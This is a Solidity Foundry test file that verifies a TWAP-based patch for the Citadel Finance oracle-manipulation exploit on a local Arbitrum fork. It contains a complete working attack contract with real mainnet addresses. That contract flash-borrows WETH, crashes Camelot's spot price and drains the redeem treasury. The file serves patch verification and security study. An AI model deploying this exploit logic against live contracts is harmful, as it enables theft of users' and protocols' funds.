// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Citadel Finance (Jan 2024) spot-price oracle manipulation.
//
// The fix (patch/fix.diff): CitadelRedeem.redeem()'s fixed-rate WETH path no longer converts
// the redeemed CIT's known USD value to WETH with camelotRouter.getAmountsOut() (Camelot's spot
// reserves). It uses the 30-minute TWAP of the Uniswap V3 WETH/USDC pool's built-in oracle
// (observe() + Uniswap's getSqrtRatioAtTick / getQuoteAtTick math). The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/...) compiled with the on-chain
// contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2024-01-CitadelFinance_exp --match-path test/CitadelFinance_patch.sol -vv

interface ICitadelStaking {
    function redeemCalculator(address user) external view returns (uint256[2][2] memory);
    function getCITInUSDAllFixedRates(address user, uint256 amount) external view returns (uint256);
    function deposit(address token, uint256 amount, uint8 rate) external;
    function getTotalTokenStakedForUser(address user, uint8 rate, address token) external view returns (uint256);
}

interface ICitadelRedeem {
    function redeem(uint256 underlying, uint256 token, uint256 amount, uint8 rate) external;
}

interface ICamelotRouter {
    function getAmountsOut(uint256 amountIn, address[] memory path) external view returns (uint256[] memory amounts);
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] memory path,
        address to,
        address referrer,
        uint256 deadline
    ) external;
}

interface IUniV3FlashPool {
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
}

interface IERC20Min {
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function balanceOf(address) external view returns (uint256);
}

ICitadelStaking constant CitadelStaking = ICitadelStaking(0x5e93c07a22111b327EE0EaEC64028064448ae848);
ICitadelRedeem constant CitadelRedeem = ICitadelRedeem(0x34b666992fcCe34669940ab6B017fE11e5750799);
IUniV3FlashPool constant WETH_USDC = IUniV3FlashPool(0xC31E54c7a869B9FcBEcc14363CF510d1c41fa443);
IERC20Min constant WETH = IERC20Min(0x82aF49447D8a07e3bd95BD0d56f35241523fBab1);
IERC20Min constant USDC = IERC20Min(0xFF970A61A04b1cA14834A43f5dE4533eBDDB5CC8);
IERC20Min constant CIT = IERC20Min(0x43cF1856606df2CB22AEdbA1a3e23725f1594E81);
ICamelotRouter constant CamelotRouter = ICamelotRouter(0xc873fEcbd354f5A56E00E710B90EF4201db2448d);
address constant citadelTreasury = 0x5ed32847e33844155c18944Ae84459404e432620;

/// The DeFiHackLabs attack from test/CitadelFinance_exp.sol (inline in ContractTest there),
/// moved into its own contract so it can run against both versions. Logic unchanged.
contract CitadelAttacker {
    function stake() external {
        uint256 bal = CIT.balanceOf(address(this));
        CIT.approve(address(CitadelStaking), bal);
        CitadelStaking.deposit(address(CIT), bal, 1);
    }

    function run() external {
        uint256 wethAmount = 4500 * 1e18;
        WETH_USDC.flash(address(this), wethAmount, 0, abi.encode(wethAmount));
    }

    function uniswapV3FlashCallback(uint256 fee0, uint256, bytes calldata data) external {
        uint256 borrowedWETHAmount = abi.decode(data, (uint256));
        WETH.approve(address(CamelotRouter), borrowedWETHAmount);
        _swap(address(WETH), address(USDC), borrowedWETHAmount); // crash WETH's Camelot price

        address[] memory path = new address[](2);
        path[0] = address(WETH);
        path[1] = address(USDC);
        uint256 amountOutUSDC = CamelotRouter.getAmountsOut(WETH.balanceOf(citadelTreasury), path)[1];

        uint256 amountCITAvailable =
            CitadelStaking.redeemCalculator(address(this))[0][1] + CitadelStaking.redeemCalculator(address(this))[1][1];
        uint256 citInUSD = CitadelStaking.getCITInUSDAllFixedRates(address(this), amountCITAvailable);
        uint256 redeemAmount = amountCITAvailable;
        if (amountOutUSDC < citInUSD / 10 ** 12) redeemAmount = redeemAmount / 3;

        CitadelRedeem.redeem(1, 0, redeemAmount, 1); // fixed-rate CIT -> WETH

        USDC.approve(address(CamelotRouter), USDC.balanceOf(address(this)));
        _swap(address(USDC), address(WETH), USDC.balanceOf(address(this))); // unwind
        WETH.transfer(address(WETH_USDC), borrowedWETHAmount + fee0); // repay
    }

    function _swap(address tokenIn, address tokenOut, uint256 amount) private {
        address[] memory path = new address[](2);
        path[0] = tokenIn;
        path[1] = tokenOut;
        CamelotRouter.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            amount, 0, path, address(this), address(0), block.timestamp + 1000
        );
    }
}

contract CitadelFinancePatchTest is Test {
    address constant TARGET = 0x34b666992fcCe34669940ab6B017fE11e5750799;
    address constant POOL = 0xC31E54c7a869B9FcBEcc14363CF510d1c41fa443;
    string constant PATCHED_RUNTIME = "patch/runtime/0x34b666992fcce34669940ab6b017fe11e5750799.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8547", 174_659_183);
        vm.label(TARGET, "CitadelRedeem");
        vm.label(POOL, "WETH_USDC_V3");
        vm.label(citadelTreasury, "CitadelTreasury");
        _loadOracleObservations();
    }

    function _applyPatch() internal {
        vm.etch(TARGET, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// The sparse fork snapshot (anvil_state.json) holds only the pool slots the original attack
    /// touched. The patched redeem() also reads the pool's observation ring through observe().
    /// These are the real values of the observations[] slots (slot 8 + index) that observe([1800, 0])
    /// reads at the attack's timestamp, read at block 174,659,183 from an Arbitrum archive node
    /// (the same values are the overlay's storageOverrides).
    function _loadOracleObservations() internal {
        vm.store(POOL, bytes32(uint256(0x31f7)), bytes32(0x01000000000000141643c1c9d80e3c4e28f6d8a128fff17541334f2965af8bad));
        vm.store(POOL, bytes32(uint256(0x31f8)), bytes32(0x01000000000000141643c1ca1aef2567e419d00d74fff175410bcca765af8bba));
        vm.store(POOL, bytes32(uint256(0x51f7)), bytes32(0x01000000000000141643caafef909051a51162e89cfff16faa5d4de665b16245));
        vm.store(POOL, bytes32(uint256(0x51f8)), bytes32(0x01000000000000141643caaff8c9ec03d29009b7dffff16faa57390065b16247));
        vm.store(POOL, bytes32(uint256(0x61f7)), bytes32(0x01000000000000141643d1280ceaf1da17c0162e52fff16b63fcbe5065b2ca26));
        vm.store(POOL, bytes32(uint256(0x61f8)), bytes32(0x01000000000000141643d12815e23aa7757bfaa41dfff16b63f6a95065b2ca28));
        vm.store(POOL, bytes32(uint256(0x69f7)), bytes32(0x01000000000000141643d5513771818783625a8e08fff168903459b365b3b834));
        vm.store(POOL, bytes32(uint256(0x69f8)), bytes32(0x01000000000000141643d551486eec66ceef61b52efff168902831bf65b3b838));
        vm.store(POOL, bytes32(uint256(0x6df7)), bytes32(0x01000000000000141643d6625e070d69e8f65e0ae0fff167cb2581b765b3f912));
        vm.store(POOL, bytes32(uint256(0x6df8)), bytes32(0x01000000000000141643d6626ae6a848846e9efa71fff167cb1c651365b3f915));
        vm.store(POOL, bytes32(uint256(0x6ff7)), bytes32(0x01000000000000141643d7b73d7c04242ef3999460fff166d4fde3ce65b44a1a));
        vm.store(POOL, bytes32(uint256(0x6ff8)), bytes32(0x01000000000000141643d7b768586e811586c9c5f5fff166d4df848865b44a24));
        vm.store(POOL, bytes32(uint256(0x70f7)), bytes32(0x01000000000000141643d8d9e17f3e9b0caff90d72fff165ffa5676665b4905a));
        vm.store(POOL, bytes32(uint256(0x70f8)), bytes32(0x01000000000000141643d8dac54a8dcca0a427d757fff165fefe5c7865b49091));
        vm.store(POOL, bytes32(uint256(0x7177)), bytes32(0x01000000000000141643d9598e9b1991fb541f8f0dfff165a14ae9d165b4af6a));
        vm.store(POOL, bytes32(uint256(0x7178)), bytes32(0x01000000000000141643d959a76caf295f96aa9b42fff165a138af2d65b4af70));
        vm.store(POOL, bytes32(uint256(0x71b7)), bytes32(0x01000000000000141643d9a49073c102c31b1dbfe1fff1656a33dab865b4c18c));
        vm.store(POOL, bytes32(uint256(0x71b8)), bytes32(0x01000000000000141643d9a6cfa010d3c290166a92fff165688d8b2065b4c217));
        vm.store(POOL, bytes32(uint256(0x71c7)), bytes32(0x01000000000000141643d9aa9bc80f36bf8668861ffff16565c3938265b4c302));
        vm.store(POOL, bytes32(uint256(0x71c8)), bytes32(0x01000000000000141643d9af8a942ab1095493d247fff1656221f46065b4c434));
        vm.store(POOL, bytes32(uint256(0x71cb)), bytes32(0x01000000000000141643d9b1fdd9c33766e178ce45fff16560542f9565b4c4cc));
        vm.store(POOL, bytes32(uint256(0x71cc)), bytes32(0x01000000000000141643d9b2a342885193ec19f37dfff1655fdaa9e565b4c4f4));
        vm.store(POOL, bytes32(uint256(0x71cd)), bytes32(0x01000000000000141643d9b2e149d23b64d0166172fff1655fad17b465b4c503));
        vm.store(POOL, bytes32(uint256(0x71ce)), bytes32(0x01000000000000141643d9b2e98f0f4980aa3809b4fff1655fa7043265b4c505));
        vm.store(POOL, bytes32(uint256(0x71cf)), bytes32(0x01000000000000141643d9b2fa198965b85e7b5a39fff1655f9add2a65b4c509));
        vm.store(POOL, bytes32(uint256(0x71d0)), bytes32(0x01000000000000141643d9b3025ec673d4389d027bfff1655f94c9a265b4c50b));
        vm.store(POOL, bytes32(uint256(0x71d7)), bytes32(0x01000000000000141643d9b48f8e870dece264775bfff1655e711cf665b4c56b));
        vm.store(POOL, bytes32(uint256(0x71d8)), bytes32(0x01000000000000141643d9b4b0a7e2ba58bfc7aa08fff1655e58ce8665b4c573));
        vm.store(POOL, bytes32(uint256(0x71f6)), bytes32(0x01000000000000141643d9c073f9ee821eb75f9ef2fff16555b4f7da65b4c84b));
        vm.store(POOL, bytes32(uint256(0x71f7)), bytes32(0x01000000000000141643727cad2e601c1b92ae6120fff1a3bd16bdf865a02a22));
        vm.store(POOL, bytes32(uint256(0xf1f6)), bytes32(0x01000000000000141643a36ac1480780e4c8309930fff18810ae610a65a9546b));
        vm.store(POOL, bytes32(uint256(0xf1f7)), bytes32(0x01000000000000141643a36ad0e1daaf17ed034bc3fff18810a54f5865a9546e));
    }

    /// Stake 2,653 CIT at the fixed rate, then roll/warp to the attack block as the PoC does.
    function _stakeAndWait(address staker, bool asContract) internal {
        deal(address(CIT), staker, 2653 * 1e18);
        if (asContract) {
            CitadelAttacker(staker).stake();
        } else {
            vm.startPrank(staker);
            CIT.approve(address(CitadelStaking), 2653 * 1e18);
            CitadelStaking.deposit(address(CIT), 2653 * 1e18, 1);
            vm.stopPrank();
        }
        vm.roll(174_662_726);
        vm.warp(block.timestamp + 15 minutes + 13 seconds);
    }

    /// Control: on the original code the treasury overpays ~24.84 WETH and the attacker keeps ~21.33.
    function test_vulnerable_treasuryDrained() public {
        CitadelAttacker attacker = new CitadelAttacker();
        _stakeAndWait(address(attacker), true);
        uint256 treasuryBefore = WETH.balanceOf(citadelTreasury);
        attacker.run();
        uint256 lost = treasuryBefore - WETH.balanceOf(citadelTreasury);
        emit log_named_decimal_uint("vulnerable: treasury WETH lost", lost, 18);
        emit log_named_decimal_uint("vulnerable: attacker WETH profit", WETH.balanceOf(address(attacker)), 18);
        assertGt(WETH.balanceOf(address(attacker)), 20 ether, "vulnerable redeem should be drained");
    }

    /// Patched: the same attack. redeem() now pays the TWAP value (~0.055 WETH), so the attacker
    /// cannot cover the flash-loan fee and the swap slippage: the repayment reverts and the
    /// whole transaction, including the redeem, is rolled back.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        CitadelAttacker attacker = new CitadelAttacker();
        _stakeAndWait(address(attacker), true);
        uint256 treasuryBefore = WETH.balanceOf(citadelTreasury);
        uint256 stakedBefore = CitadelStaking.getTotalTokenStakedForUser(address(attacker), 1, address(CIT));

        vm.expectRevert(bytes("ERC20: transfer amount exceeds balance"));
        attacker.run();

        emit log_named_decimal_uint("patched: treasury WETH before", treasuryBefore, 18);
        emit log_named_decimal_uint("patched: treasury WETH after", WETH.balanceOf(citadelTreasury), 18);
        assertEq(WETH.balanceOf(citadelTreasury), treasuryBefore, "treasury keeps its WETH");
        assertEq(WETH.balanceOf(address(attacker)), 0, "attacker gains nothing");
        assertEq(
            CitadelStaking.getTotalTokenStakedForUser(address(attacker), 1, address(CIT)), stakedBefore, "stake intact"
        );
    }

    /// Patched: the fixed-rate WETH redeem itself still works for the attacker's exact inputs, but
    /// with the pool crashed it pays only the TWAP value of the CIT, not 24.84 WETH. (Measured by
    /// calling redeem() directly inside a pool manipulation, without the repayment.)
    function test_patched_manipulatedPoolPaysFairValue() public {
        _applyPatch();
        address user = makeAddr("staker");
        _stakeAndWait(user, false);
        uint256 avail = CitadelStaking.redeemCalculator(user)[0][1];
        uint256 amount = avail / 3;
        uint256 usd = CitadelStaking.getCITInUSDAllFixedRates(user, amount); // 1e18 USD

        // Crash WETH's Camelot price with 4,500 WETH, as the attack does.
        address whale = makeAddr("whale");
        deal(address(WETH), whale, 4500 ether);
        vm.startPrank(whale);
        WETH.approve(address(CamelotRouter), 4500 ether);
        address[] memory path = new address[](2);
        path[0] = address(WETH);
        path[1] = address(USDC);
        CamelotRouter.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            4500 ether, 0, path, whale, address(0), block.timestamp
        );
        vm.stopPrank();

        uint256 before = WETH.balanceOf(user);
        vm.prank(user);
        CitadelRedeem.redeem(1, 0, amount, 1);
        uint256 paid = WETH.balanceOf(user) - before;
        emit log_named_decimal_uint("patched: USD value redeemed", usd, 18);
        emit log_named_decimal_uint("patched: WETH paid with Camelot crashed", paid, 18);
        // USD value / paid = implied ETH price; it must be a real ETH price (~$2,250), not ~$5.
        assertGt(paid, 0, "redeem pays out");
        assertApproxEqRel((usd / 1e12) * 1e18 / paid, 2250e6, 0.02e18, "paid at ~$2,250 per WETH");
    }

    /// Patched: an honest fixed-rate WETH redeem pays the CIT's USD value at the market ETH price:
    /// the TWAP payout is within 1% of what the old formula (Camelot's undisturbed spot) paid.
    function test_patched_honestRedeemStillWorks() public {
        _applyPatch();
        address user = makeAddr("staker");
        _stakeAndWait(user, false);
        uint256 avail = CitadelStaking.redeemCalculator(user)[0][1];
        assertGt(avail, 0, "a slice is redeemable");

        uint256 half = avail / 2;
        uint256 usd = CitadelStaking.getCITInUSDAllFixedRates(user, half);
        address[] memory path = new address[](2);
        path[0] = address(USDC);
        path[1] = address(WETH);
        uint256 spotQuote = CamelotRouter.getAmountsOut(usd / 1e12, path)[1]; // undisturbed pool

        uint256 stakedBefore = CitadelStaking.getTotalTokenStakedForUser(user, 1, address(CIT));
        uint256 wethBefore = WETH.balanceOf(user);
        vm.prank(user);
        CitadelRedeem.redeem(1, 0, half, 1);
        uint256 paid = WETH.balanceOf(user) - wethBefore;
        emit log_named_decimal_uint("patched: honest WETH redeem paid", paid, 18);
        emit log_named_decimal_uint("patched: Camelot spot quote (old formula)", spotQuote, 18);
        assertApproxEqRel(paid, spotQuote, 0.01e18, "TWAP payout matches the fair spot quote");
        assertEq(
            stakedBefore - CitadelStaking.getTotalTokenStakedForUser(user, 1, address(CIT)), half, "redeemed CIT leaves the stake"
        );
    }
}
